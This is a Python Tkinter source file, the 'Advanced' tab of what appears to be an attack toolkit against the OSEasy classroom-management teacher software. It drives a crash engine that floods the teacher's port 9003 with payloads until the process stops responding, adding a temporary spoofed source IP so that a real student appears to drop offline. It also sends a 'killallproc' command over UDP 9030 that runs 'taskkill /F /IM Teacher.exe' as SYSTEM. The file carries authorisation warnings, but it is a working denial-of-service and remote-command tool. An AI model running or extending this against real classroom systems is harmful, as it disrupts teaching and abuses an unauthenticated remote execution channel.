# -*- coding: utf-8 -*-
"""「高级」页：目前只有「远程崩溃教师端」，后续的高级工具都往这里放。

每轮生成一条随机路径并转成十六进制文本发出，再发一条固定的 188 字节第二包；
两包各收一次回包，只有两次都没拿到数据才做一次重连探测，重连失败即判为已无响应。
界面把过程完整摊开：每轮的 r1/r2、路径明文、累计字节与耗时。
"""
from __future__ import annotations

import time
import tkinter as tk
from tkinter import filedialog, ttk

from oseasy_toolkit.app.gui.common.collapse import CollapsibleNotes
from oseasy_toolkit.app.gui.common.picker import TeacherIpPicker
from oseasy_toolkit.app.gui.common.log_area import LogArea
from oseasy_toolkit.domain import crashpayload as CP
from oseasy_toolkit.features.crash import CrashEngine, CrashOptions, validate_target
from oseasy_toolkit.features.crash.source import SourceAddress
from oseasy_toolkit.features.udp import mmpc9030 as S


def _ts():
    return time.strftime("%Y%m%d-%H%M%S")


class AdvancedTab(ttk.Frame):
    """高级工具集合。"""

    def __init__(self, parent, app):
        ttk.Frame.__init__(self, parent, padding=6)
        self.app = app
        self.engine = None
        self._source = None          # 临时第二 IP 的生命周期（不用时为 None）
        self._running = False
        self._rounds = 0
        self._bytes = 0

        left = ttk.Frame(self)
        left.grid(row=0, column=0, sticky="nsew", padx=(0, 6))

        # ---------------- 目标
        target = ttk.LabelFrame(left, text="目标", padding=6)
        target.grid(row=0, column=0, sticky="we")
        # 教师机 IP 启动时已扫描进缓存：这里只自动读取，不重复监听 7777；
        # 需要刷新时用顶部的「刷新教师机列表」。
        self.picker = TeacherIpPicker(target, app, on_log=self._log,
                                      show_find=False)
        self.picker.grid(row=0, column=0, sticky="we")

        port_row = ttk.Frame(target)
        port_row.grid(row=1, column=0, sticky="we", pady=(6, 0))
        ttk.Label(port_row, text="端口").pack(side="left")
        self.v_port = tk.StringVar(value=str(CP.DEFAULT_PORT))
        ttk.Entry(port_row, textvariable=self.v_port, width=8).pack(side="left", padx=(6, 0))
        ttk.Label(port_row, text="（默认 9003，可改）",
                  foreground="#666666").pack(side="left", padx=(6, 0))

        # ---------------- 源 IP（决定教师端把谁当成"新上线的学生"）
        src_row = ttk.Frame(target)
        src_row.grid(row=2, column=0, sticky="we", pady=(6, 0))
        ttk.Label(src_row, text="发送自").pack(side="left")
        self.v_src_ip = tk.StringVar(value="")
        ttk.Entry(src_row, textvariable=self.v_src_ip, width=16).pack(side="left", padx=6)
        self.btn_pick_src = ttk.Button(src_row, text="挑空闲 IP", command=self.pick_source)
        self.btn_pick_src.pack(side="left")
        self.v_auto_ip = tk.BooleanVar(value=True)
        ttk.Checkbutton(target, text="临时 IP：开始前加、结束后删（需管理员）",
                        variable=self.v_auto_ip).grid(row=3, column=0, sticky="w", pady=(4, 0))
        # 四行原理说明默认收起：只有第一次配置时才需要读，常驻会把整块顶高
        self.why = CollapsibleNotes(
            target, "说明：为什么要「临时 IP」", (
                "教师端按「对端 IP」登记会话：同 IP 再来一条连接，它会先向旧会话告别（0x56）",
                "再处理新连接——崩溃后不再重连，于是那台真学生会显示掉线。",
                "所以默认勾着「临时 IP」：开始前自动挑一个空闲地址加上（DHCP 网卡会先开启",
                "DHCP/静态 IP 共存，避免临时地址把自动获取顶掉），发完删掉，",
                "教师端看到的是另一台「学生」。只有取消勾选且「发送自」留空时才用本机地址。",
            ), wraplength=560)
        self.why.grid(row=4, column=0, sticky="we", pady=(4, 0))

        # ---------------- 参数
        params = ttk.LabelFrame(left, text="参数", padding=6)
        params.grid(row=1, column=0, sticky="we", pady=(6, 0))
        self.v_connect = tk.StringVar(value="3")
        self.v_recv = tk.StringVar(value="2")
        self.v_rounds = tk.StringVar(value="0")
        self.v_seconds = tk.StringVar(value="0")
        self.v_gap = tk.StringVar(value="0")
        for row, (label, var, hint) in enumerate((
                ("连接超时(秒)", self.v_connect, "连不上时最多等多久"),
                ("接收超时(秒)", self.v_recv, "等回包的时间，超时按无数据继续"),
                ("轮次上限", self.v_rounds, "0 = 不限，直到给出结论"),
                ("时长上限(秒)", self.v_seconds, "0 = 不限"),
                ("轮间隔(秒)", self.v_gap, "0 = 连打"))):
            ttk.Label(params, text=label).grid(row=row, column=0, sticky="w", pady=1)
            ttk.Entry(params, textvariable=var, width=8).grid(
                row=row, column=1, sticky="w", padx=6, pady=1)
            ttk.Label(params, text=hint, foreground="#666666").grid(
                row=row, column=2, sticky="w", pady=1)
        self.v_second = tk.BooleanVar(value=True)
        ttk.Checkbutton(params, text="发送第二包（188 字节十六进制伪 JPEG 文本）",
                        variable=self.v_second).grid(
            row=5, column=0, columnspan=3, sticky="w", pady=(4, 0))

        # ---------------- 操作
        actions = ttk.LabelFrame(left, text="操作", padding=6)
        actions.grid(row=2, column=0, sticky="we", pady=(6, 0))
        self.btn_start = ttk.Button(actions, text="开始崩溃", command=self.start)
        self.btn_start.pack(side="left")
        self.btn_stop = ttk.Button(actions, text="停止", command=self.stop, state="disabled")
        self.btn_stop.pack(side="left", padx=4)
        ttk.Button(actions, text="预览载荷", command=self.preview).pack(side="left")
        # 快捷退出教师端：向选中教师机 9030 发 killallproc（cmd3 写入 kill3.bat，
        # 以 SYSTEM 执行 taskkill /F /IM Teacher.exe）——不必再去 9030 页手填报文。
        self.btn_exit_teacher = ttk.Button(actions, text="退出教师端",
                                           command=self.exit_teacher)
        self.btn_exit_teacher.pack(side="left", padx=(12, 0))

        # ---------------- 状态
        status = ttk.LabelFrame(left, text="状态", padding=6)
        status.grid(row=3, column=0, sticky="we", pady=(6, 0))
        self.v_st_round = tk.StringVar(value="轮次 0")
        self.v_st_recv = tk.StringVar(value="最近一轮：（未开始）")
        self.v_st_verdict = tk.StringVar(value="判定：（未开始）")
        self.v_st_total = tk.StringVar(value="累计：0 字节，耗时 0.0 秒")
        for i, var in enumerate((self.v_st_round, self.v_st_recv,
                                self.v_st_verdict, self.v_st_total)):
            ttk.Label(status, textvariable=var, justify="left").grid(
                row=i, column=0, sticky="w")

        # ---------------- 日志
        self.log = LogArea(self, height=26, initialfile="advanced.log")
        self.log.grid(row=0, column=1, sticky="nsew")

        ttk.Label(left,
                  text="每轮生成一条随机路径，转成十六进制文本后发出，再发一条固定的 188 字节第二包；\n"
                       "两包各收一次回包，只有两次都没拿到数据才做一次重连探测，重连失败即判为已无响应。\n"
                       "发送的是十六进制文本本身，不是解码后的二进制，「预览载荷」可看原样内容。\n"
                       "收发都有超时，可设轮次/时长上限，随时可停。\n"
                       "判定成功说明教师端已无响应，通常要重启教师端；只在自有或已获授权的设备上使用。\n",
                  foreground="#666666", justify="left").grid(
            row=4, column=0, sticky="w", pady=(8, 0))

        self.columnconfigure(1, weight=1)
        self.rowconfigure(0, weight=1)

        self.log.log("就绪。目标 IP 自动读取启动时缓存的教师机，可在顶部点「刷新教师机列表」更新，也可以手填。", "info")

    # ------------------------------------------------------------ 日志
    def _log(self, text, tag="info"):
        try:
            self.log.log(text, tag)
        except tk.TclError:
            pass

    def on_teachers_refreshed(self, result=None):
        """顶部刷新教师机列表完成后，把新 IP 同步到本页输入框。"""
        try:
            self.picker.refresh_from_cache(result, announce=True)
        except Exception:            # noqa: BLE001 - 页面刷新失败不影响顶部按钮
            pass

    def _save(self, lines):
        for text, tag in lines:
            self._log(text, tag)

    def save_log(self):
        return self.log.save()

    # ------------------------------------------------------------ 预览
    def preview(self):
        """只造一轮载荷并展示，不连接目标（不产生任何流量）。"""
        round_data = CP.build_round()
        self._log("预览（未发送）：", "head")
        for line in CP.describe_round(round_data).splitlines():
            self._log("  " + line, "info")
        hex_text = round_data["hex_text"]
        self._log("  第一包前 48 字符：%s…" % hex_text[:48], "dim")
        self._log("  第一包后 24 字符：…%s" % hex_text[-24:], "dim")
        self._log("  第二包（188 字符，固定）：%s…%s"
                  % (CP.JPEG_HEX[:24], CP.JPEG_HEX[-12:]), "dim")
        self._log("  说明：上线的是十六进制文本本身，不是解码后的二进制。", "warn")

    # ------------------------------------------------------------ 运行
    def _crash_options(self):
        opts = CrashOptions(
            host=self.picker.get(),
            port=self.v_port.get().strip() or CP.DEFAULT_PORT,
            connect_timeout=self.v_connect.get().strip() or 3,
            recv_timeout=self.v_recv.get().strip() or 2,
            max_rounds=self.v_rounds.get().strip() or 0,
            max_seconds=self.v_seconds.get().strip() or 0,
            round_gap=self.v_gap.get().strip() or 0,
            second_packet=self.v_second.get(),
            src_ip=self.v_src_ip.get().strip())
        return opts.validated()

    def start(self):
        if self.app.remote_ask('高级：崩溃载荷', 'zero --listen 0.0.0.0:9003'):
            return
        if self._running:
            return
        try:
            opts = self._crash_options()
        except ValueError as exc:
            self._log(str(exc), "err")
            return
        if not self.app.confirm(
                "将向 %s:%d 连续发送崩溃载荷。\n\n"
                "判定成功意味着教师端进程已无响应，通常需要重启教师端。\n"
                "请确认目标是你自有或已获授权的设备。\n\n确定开始？"
                % (opts.host, opts.port)):
            return

        self._rounds = 0
        self._bytes = 0
        self._running = True
        self._set_running(True)
        self.v_st_round.set("轮次 0")
        self.v_st_recv.set("最近一轮：（等待第一轮）")
        self.v_st_verdict.set("判定：（进行中）")
        self._log("=" * 56, "head")
        self.engine = CrashEngine(opts, on_event=self._on_engine_event)
        self._source = None
        if self.v_auto_ip.get():
            self._source = SourceAddress(ip=opts.src_ip, on_log=self._source_log)
        self._log("开始 → %s:%d" % (opts.host, opts.port), "head")
        self.app.bg.submit(self._run_job,
                           on_done=self._finished, on_error=self._failed)

    # ------------------------------------------------ 退出教师端（9030 killallproc）
    def exit_teacher(self):
        """向已选教师机的 9030 端口发送 killallproc，直接 taskkill 掉 Teacher.exe。"""
        host = self.picker.get().strip()
        try:
            host, _port = validate_target(host, S.UDP_PORT)
        except ValueError as exc:
            self._log("退出教师端：%s" % exc, "err")
            return
        if not self.app.confirm(
                "将向 %s:%d 发送退出教师端指令（killallproc → kill3.bat，"
                "以 SYSTEM 执行 taskkill /F /IM Teacher.exe）。\n\n"
                "Teacher.exe 会被强制结束，学生端会掉线；请确认目标是你自有或"
                "已获授权的设备。\n\n确定继续？" % (host, S.UDP_PORT)):
            return
        self._log("发送退出教师端指令 → %s:%d …" % (host, S.UDP_PORT), "head")

        def work():
            return S.deploy_agent_cmd3(host, "taskkill /F /IM Teacher.exe")

        def done(res):
            note = S.deploy_blocker(host, res)
            if note:
                self._log(note, "err")
                return
            self._log("退出教师端指令已发出（sent=%s）；Teacher.exe 应已被 SYSTEM "
                      "结束，日志里不再有教师端响应即生效" % res.get("sent"),
                      "done")

        def failed(exc):
            self._log("退出教师端失败：%s" % exc, "err")

        self.app.bg.submit(work, on_done=done, on_error=failed)

    # ------------------------------------------------ 源地址（临时第二 IP）
    def _source_log(self, text, tag="info"):
        self.app.bg.post(lambda: self._log(text, tag))

    def _run_job(self):
        """后台线程：先把临时地址加上（可选），再跑引擎，最后无论如何都删掉。"""
        src = self._source
        if src is not None:
            ok, ip, reason = src.ensure()
            if ok:
                self.engine.opts.src_ip = ip
                self._source_log("临时地址就绪：%s（%s）" % (ip, reason[:120]), "done")
            else:
                # 关键：回退时必须清掉界面里留下的「发送自」地址。否则引擎会
                # 继续 bind 到一个没加上的地址，每轮 connect 都失败，看起来像
                # 「崩溃功能一直是判失败」，日志却写着已改用本机地址。
                self.engine.opts.src_ip = ""
                self._source_log("临时地址不可用（%s），改用本机地址发送" % reason[:160],
                                 "warn")
        try:
            return self.engine.run()
        finally:
            if src is not None:
                ok, reason = src.release()
                self._source_log("临时地址清理：%s" % reason[:160],
                                 "info" if ok else "err")

    def pick_source(self):
        """后台挑一个空闲地址填进输入框（ARP 判活要一两秒，不能卡界面）。"""
        def job():
            src = SourceAddress()
            ip = src.pick()
            self.app.bg.post(lambda: self.v_src_ip.set(ip))
            self._source_log("%s：候选 %s → %s"
                             % (src.describe(),
                                "/".join(src.candidates()) or "（网段未知）",
                                ip or "没有空闲地址"), "info")

        def failed(exc):
            self._source_log("挑地址失败：%s" % exc, "err")

        self.app.bg.submit(job, on_done=lambda _res: None, on_error=failed)

    def _on_engine_event(self, kind, data):
        """引擎在后台线程里回调，统一搬到主线程再碰 Tk。"""
        self.app.bg.post(lambda k=kind, d=data: self._handle(k, d))

    def _handle(self, kind, data):
        if kind == "log":
            text, tag = data
            self._log(text, tag)
            return
        if kind == "round":
            self._rounds = data["index"]
            self._bytes += data["first_bytes"] + (data["second_bytes"]
                                                  if self.v_second.get() else 0)
            self.v_st_round.set("轮次 %d" % data["index"])
            self.v_st_recv.set("最近一轮：r1=%s，r2=%s（%.2fs）"
                               % (data["r1_text"], data["r2_text"], data["cost"]))
            self._log("#%d 路径 %s" % (data["index"], data["path"]), "dim")
            self._log("#%d 首包 %d 字节 / 次包 %d 字节；r1=%s，r2=%s；耗时 %.2fs"
                      % (data["index"], data["first_bytes"], data["second_bytes"],
                         data["r1_text"], data["r2_text"], data["cost"]), "info")
            return
        if kind == "verdict":
            state = data.get("state")
            self.v_st_verdict.set("判定：%s" % data.get("text"))
            tag = {"crashed": "done", "alive": "warn",
                   "connect_failed": "err"}.get(state, "info")
            self._log("[判定] %s" % data.get("text"), tag)
            return
        if kind == "done":
            self.v_st_total.set("累计：%d 字节，耗时 %.1f 秒，轮次 %d，探测 %d 次"
                                % (data.get("sent_bytes", 0), data.get("elapsed", 0.0),
                                   data.get("rounds", 0), data.get("probes", 0)))
            return

    def _finished(self, stats):
        self._running = False
        self._set_running(False)
        if stats:
            self.v_st_total.set("累计：%d 字节，耗时 %.1f 秒，轮次 %d，探测 %d 次"
                                % (stats.get("sent_bytes", 0), stats.get("elapsed", 0.0),
                                   stats.get("rounds", 0), stats.get("probes", 0)))
        self._log("结束（%s）" % (stats or {}).get("verdict", "unknown"), "head")

    def _failed(self, exc):
        self._running = False
        self._set_running(False)
        self._log("引擎异常：%s" % exc, "err")
        self.v_st_verdict.set("判定：内部错误")

    def stop(self):
        if self.engine is not None and self._running:
            self._log("正在停止…（当前连接收工后立即退出）", "warn")
            self.engine.stop()

    def _set_running(self, running):
        self.btn_start.configure(state="disabled" if running else "normal")
        self.btn_stop.configure(state="normal" if running else "disabled")

    # ------------------------------------------------------------ 生命周期
    def shutdown(self):
        if self.engine is not None:
            try:
                self.engine.stop()
            except Exception:
                pass
        self._running = False
        try:
            self.picker.shutdown()
        except Exception:
            pass
        try:
            self._set_running(False)
        except tk.TclError:
            pass
